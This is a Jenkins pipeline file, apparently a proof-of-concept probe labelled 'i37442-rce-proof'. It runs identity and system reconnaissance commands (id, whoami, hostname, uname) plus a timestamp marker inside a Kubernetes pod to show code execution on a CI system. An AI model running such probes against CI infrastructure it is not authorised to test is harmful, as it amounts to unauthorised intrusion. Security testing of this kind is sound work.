#!/usr/bin/env groovy
// i37442 probe
pipeline {
  agent {
    kubernetes {
      label "i37442-${UUID.randomUUID().toString()}"
      defaultContainer 'jnlp'
      yaml """
apiVersion: v1
kind: Pod
spec:
  containers:
  - name: node
    image: node:11.7-alpine
    imagePullPolicy: Always
    command:
    - "tail"
    - "-f"
    - "/dev/null"
"""
    }
  }
  stages {
    stage('i37442-rce-proof') {
      steps {
        sh 'id; whoami; hostname; uname -a; echo I37442_MARKER_$(date +%s)'
      }
    }
  }
}
